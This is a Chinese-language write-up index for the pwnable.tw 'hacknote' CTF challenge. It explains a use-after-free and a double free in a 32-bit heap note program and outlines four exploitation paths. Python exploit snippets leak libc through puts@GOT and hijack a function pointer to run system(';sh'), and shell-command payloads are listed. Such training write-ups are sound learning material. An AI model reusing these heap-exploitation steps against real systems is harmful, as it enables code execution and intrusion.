---
tags:
  - use-after-free
  - got-overwrite
  - ret2libc
platform: pwnable.tw
points: 150
arch: i386
libc: glibc-2.23
relro: partial
canary: yes
nx: yes
pie: no
references:
  - https://pwnable.tw/challenge/
description: "笔记管理中的 use-after-free 漏洞允许将用户数据重新分配到笔记元数据 chunk 中，从而覆盖打印函数指针以调用 system。"
proof-of-concept: no
---

# hacknote — pwnable.tw (150 分)

[← 返回 pwnable.tw 题目索引](README.md)

> `nc chall.pwnable.tw 10102`
>
> Flag: `FLAG{...}`（动态）

## 题目概览

一个经典的堆笔记管理二进制（i386、No PIE、Partial RELRO、NX、Stack Canary），基于 glibc 2.23（32 位）编译。程序提供四个操作：Add Note、Delete Note、Print Note 和 Exit。每条笔记由一个**元数据结构体**（包含一个函数指针）和一个独立的**内容缓冲区**组成，二者都在堆上分配。

```bash
checksec:
  Arch:     i386-32-little
  RELRO:    Partial RELRO        # GOT writable
  Stack:    Canary found
  NX:       NX enabled
  PIE:      No PIE               # fixed addresses
```

## 程序结构

程序维护一个全局数组 `notelist[5]`（笔记指针）以及一个 `count` 变量。每条笔记由两次堆分配表示：

### 笔记元数据结构体（8 字节，`malloc(8)`）

| 偏移 | 字段 | 类型 |
|--------|-------|------|
| `0x00` | `print_func` | `void (*)(note *)` — Print Note 时调用的函数指针 |
| `0x04` | `content` | `char *` — 指向内容缓冲区的指针 |

### 操作（伪代码）

```c
// Add Note (option 1)
void add_note() {
    if (count > 5) return;
    note *p = malloc(8);              // metadata struct
    p->print_func = 0x0804862B;       // default: prints content via puts()
    printf("Note size :"); scanf("%d", &size);
    p->content = malloc(size);        // content buffer
    printf("Content :"); read(0, p->content, size);
    notelist[count++] = p;
}

// Delete Note (option 2)  — VULNERABLE
void delete_note() {
    printf("Index :"); scanf("%d", &idx);
    if (idx < 0 || idx >= count) { puts("Out of bound!"); return; }
    if (notelist[idx]) {
        free(notelist[idx]->content);  // free content
        free(notelist[idx]);           // free metadata
        // BUG: notelist[idx] is NOT set to NULL
    }
}

// Print Note (option 3)  — triggers function pointer call
void print_note() {
    printf("Index :"); scanf("%d", &idx);
    if (idx < 0 || idx >= count) { puts("Out of bound!"); return; }
    if (notelist[idx])
        notelist[idx]->print_func(notelist[idx]);  // calls func ptr with struct as arg
}
```

## 漏洞

### V1 — Use-After-Free（主要漏洞，可利用）

**根因：** `delete_note()` 对内容缓冲区和元数据结构体都调用了 `free()`，但**没有将 `notelist[idx]` 置为 NULL**。悬垂指针仍然留在全局数组中。

```c
free(notelist[idx]->content);
free(notelist[idx]);
// notelist[idx] = NULL;   ← MISSING
```

**影响：** 删除之后，对已释放的索引调用 `print_note(idx)` 仍会解引用 `notelist[idx]`，读取偏移 `+0x00` 处的函数指针，并以结构体地址作为参数调用它。如果该已释放 chunk 已被重新分配且内容被覆盖，攻击者就能控制函数指针及其参数。

### V2 — Double Free（V1 的变体）

由于 `notelist[idx]` 从未被置空，可以对同一索引**多次**调用 `delete_note(idx)`，造成 double-free。这会破坏 fastbin 空闲链表，从而可用于 fastbin dup 攻击。一些解法利用这个变体，而非基础的 UAF。

### V3 — 未强制执行分配数量限制

`count` 变量只增不减，删除时不会递减。再加上 5 个的上限，这虽然限制了总分配次数，但无法阻止对已释放笔记的 UAF/double-free。

## 关键地址（固定，No PIE）

```python
NOTE_PRINT_FUNC = 0x0804862B   # default print function (calls puts on content)
PUTS_GOT        = 0x0804A024   # puts@GOT
READ_GOT        = 0x0804A00C   # read@GOT
PRINTF_GOT      = 0x0804A010   # printf@GOT
FREE_GOT        = 0x0804A034   # free@GOT
```

## 利用路径

所有解法都利用 V1（UAF）或 V2（double free）。核心技术相同：用攻击者可控的数据重新分配已释放笔记的元数据 chunk，从而劫持函数指针。区别在于堆的布局方式以及泄漏哪一种 libc 函数。

---

### 路径 A — Fastbin UAF：通过 `print_func` 泄漏 GOT + `system(";sh")`

**使用者：** 约 90% 的解法（100、138、1155、1251、1269、1297、1303、1387、10453、11699、12705、13060、exp.py 等）

这是标准的解法，也是最简单的堆利用模式。

**步骤：**

1. **分配两条笔记**，内容大小较小（8–32 字节）。元数据结构体（8 字节）和内容缓冲区都会落入同一个 fastbin 尺寸类别。

```python
add(16, "A"*16)   # note[0]: metadata=malloc(8), content=malloc(16)
add(16, "B"*16)   # note[1]: metadata=malloc(8), content=malloc(16)
```

2. **释放两条笔记。** 0x10 bin（8 字节可用）的 fastbin 空闲链表现在包含：
```text
fastbin[0x10]: note1_meta → note0_meta → note1_content → note0_content
```
（确切顺序取决于内容大小；当大小为 16 时，内容会进入另一个 bin。）

3. **分配一条内容大小为 8 的新笔记。** 元数据结构体 `malloc(8)` 从 fastbin 中取出 `note1_meta`；内容 `malloc(8)` 取出 `note0_meta`。此时写入内容就会覆盖 `note[0]`（已释放）的元数据：

```python
add(8, p32(0x0804862B) + p32(PUTS_GOT))
#       ^print_func        ^"content" = puts@GOT
```

4. **打印 note[0]**（已释放/悬垂的指针）。这会调用 `0x0804862B(note0_meta)`，执行 `puts(*(note0_meta+4))` = `puts(puts@GOT)` → 泄漏 `puts` 的运行时地址。

```python
show(0)
puts_addr = u32(recv(4))
libc_base = puts_addr - libc.symbols['puts']
system = libc_base + libc.symbols['system']
```

5. **释放新笔记，用 `system` + `";sh"` 重新分配：**

```python
delete(2)
add(8, p32(system) + b";sh\x00")
```

6. **再次打印 note[0]。** 这会调用 `system(note0_meta)`，执行 `system("\xXX\xXX\xXX\xXX;sh\x00")`。前 4 字节（`system` 自身的地址）会产生 command-not-found 错误，但 **`;sh`** 会通过命令串联启动一个 shell。

**为什么 `;sh` 有效：** `system()` 会启动 `/bin/sh -c <arg>`。参数是从偏移 0 开始的整个 8 字节结构体：`p32(system) + ";sh\x00"`。shell 看到由 `;` 分隔的两条命令 —— 第一条（二进制乱码）静默失败，第二条（`sh`）启动交互式 shell。解法中出现的替代写法还有：`"||sh"`、`"&&sh"`、`"; cat /home/hacknote/flag;"`、`";/bin/sh\x00"`。

**可靠性：** 100% —— 确定性，无需爆破。

---

### 路径 B — Unsorted Bin 泄漏 + Fastbin UAF

**使用者：** 解法 1220、10115、10453、12245、14032

对于内容大小 ≥ 0x80（超出 fastbin 范围）的笔记，`free()` 会把 chunk 放入 **unsorted bin**，其中的 `fd`/`bk` 指针指向 `main_arena`（libc）。这提供了另一种 libc 泄漏方式。

**步骤：**

1. **分配一条大笔记**（内容大小 ≥ 0x80，例如 0x80 或 0x400），再分配一条保护笔记以防止与 top chunk 合并。
2. **释放大笔记。** 内容 chunk 进入 unsorted bin；其 `fd`/`bk` 现在指向 `main_arena+X`。
3. **重新分配**相同大小。内容缓冲区由 unsorted bin 提供。回读用户写入数据之后的 4 个字节即可泄漏 `fd` 指针。
4. **计算 libc 基址**（根据 `main_arena` 偏移）。
5. **继续执行 fastbin UAF**（路径 A 步骤 1-6）以获得代码执行。

```python
add(0x80, "A")           # note[0] — large content
add(0x20, "B")           # note[1] — guard (prevents consolidation with top)
delete(0)                 # content goes to unsorted bin
add(0x80, "XXXX")        # reallocate; read back unsorted bin fd
show(0)                   # leak: 4 bytes of data + 4 bytes of fd pointer
libc_base = u32(recv(4)[4:8]) - main_arena_offset
```

---

### 路径 C — 大的分配重叠

**使用者：** 解法 1006、1126、1236、10128

一些解法不匹配 fastbin 尺寸，而是使用一次大分配来覆盖多个已释放的小笔记结构体。

**步骤：**

1. **分配两条笔记**，内容大小中等（128–1000 字节）。
2. **释放两条笔记。**
3. **分配一条内容很大的新笔记**（例如 1000+ 字节）。内容缓冲区会横跨旧笔记元数据结构体所在的地址。在正确偏移处布置 padding 和受控数据即可覆盖旧的函数指针字段。

```python
add(500, "A"*500)   # note[0]
add(500, "B"*500)   # note[1]
delete(1)
delete(0)
# note[0] metadata was at heap+X; with large alloc, content buffer covers it
add(1000, "P"*504 + p32(0x0804862B) + p32(PUTS_GOT))
show(1)              # triggers UAF on freed note[1]
```

到函数指针的偏移取决于 chunk 大小和堆布局（常见为 504 或 1008 字节 padding，可用 cyclic pattern 找出）。不如路径 A 优雅，但仍然可靠。

---

### 路径 D — Double Free Fastbin Dup

**使用者：** 解法 1303、1316、1384、11540

显式对同一索引触发 double-free，以破坏 fastbin 空闲链表。

```python
add(8, "sh\x00\x00")   # note[0]
add(8, "sh\x00\x00")   # note[1]
delete(0)
delete(1)
delete(0)               # double free! fastbin: note0 → note1 → note0 → ...
```

这在 fastbin 中形成环。后续分配会反复返回相同的 chunk，从而实现受控覆盖。其余部分与路径 A 相同。

## 利用原语汇总

| 原语 | 来源 | 可靠性 |
|-----------|--------|-------------|
| Use-After-Free | V1：`notelist[]` 中的悬垂指针 | 确定性 |
| Double Free | V2：释放后未置 NULL | 确定性 |
| 函数指针劫持 | UAF：覆盖被复用 chunk 中的 `print_func` | 确定性 |
| libc 泄漏（读 GOT） | 调用 `puts(GOT_entry)`（经由被劫持的 `print_func`） | 确定性 |
| libc 泄漏（unsorted bin） | 从已释放的大 chunk 读取 `main_arena` 指针 | 确定性 |
| 代码执行 | `system(";sh")`（经由被劫持的 `print_func`） | 确定性 |

## 偏移（pwnable.tw `libc_32.so.6`，glibc 2.23，32 位）

```python
puts        = 0x05f140
system      = 0x03a940
read        = 0x0d41c0
printf      = 0x049010
free        = 0x070750
main_arena  = 0x1b07b0
bin_sh      = 0x158e8b
```

## 解法 write-up

| 文件 | 主要路径 | 关键技术 | 备注 |
|------|-------------|---------------|-------|
| `exp.py` | A | Fastbin UAF → GOT 泄漏 → `system(";sh")` | 干净精简的 exploit |
| `100.md` | A | Fastbin UAF，通过 `__libc_start_main` GOT 泄漏 | Python 2 |
| `138.md` | A | Fastbin UAF → `system(";/bin/sh;")` | Ruby 实现 |
| `1006.md` | C | 大分配重叠（1000 字节），泄漏 stdout | 偏移 504/1008 padding |
| `1126.md` | C | 大分配重叠，用格式化字符串 `%19$p` 泄漏栈 | 独特：用 `printf` 作为 print_func 泄漏栈 |
| `1155.md` | A | Fastbin UAF，内容大小 20 | 极简 |
| `1220.md` | B | 通过 `main_arena` 的 unsorted bin 泄漏，大分配重叠 | 两阶段：unsorted 泄漏 + fastbin 劫持 |
| `1236.md` | C | 大分配（1000），堆基址泄漏 + libc 泄漏 | 多步骤，含堆喷射 |
| `1251.md` | A | Fastbin UAF，函数名为 `FUCK` | 简洁，注释良好 |
| `1269.md` | A | Fastbin UAF，通过 `read@GOT` 泄漏 | 标准做法 |
| `1297.md` | A | Fastbin UAF，附带 checksec 输出 | 展示二进制保护机制 |
| `1303.md` | D | Double free → fastbin dup | 显式两次释放同一索引 |
| `1316.md` | D | Double free，额外分配用于去重 | double free 后使用 3 次分配 |
| `1351.md` | A | Fastbin UAF，通过 `count` 全局变量泄漏堆 | 同时也泄漏堆地址 |
| `1384.md` | D | Double free fastbin 环 | 显式 `a→b→a` 环 |
| `10115.md` | B | Unsorted bin 泄漏 + double free | 结合两种技术 |
| `10128.md` | C | 大重叠，详细讲解 | 最佳叙述型 write-up |
| `10453.md` | B + A | Unsorted bin 泄漏，然后 fastbin | 日文，简洁 |
| `11540.md` | D | Double free，原始 `send` 配合 `%04d` 格式化 | 不寻常的 I/O 风格 |
| `12245.md` | B | Unsorted bin 泄漏 `main_arena+0x30` | 中文，对 UAF 的解释很好 |
| `12705.md` | A | 标准做法，使用 32 字节笔记 | 干净的 Python 2 |
| `13060.md` | A | 标准做法，使用 `puts@GOT` | 现代 Python 3 |

## 文件

| 文件 | 说明 |
|------|-------------|
| `exp.py` | 可用的 exploit 脚本（原生 Python，无 pwntools） |
| `desc.txt` | 题目描述 |
| `artifacts/hacknote` | 原始题目二进制（i386，stripped） |
| `artifacts/libc_32.so.6` | 远程 libc（glibc 2.23，32 位） |
| `solution/*.md` | 社区 write-up（218 篇解法） |
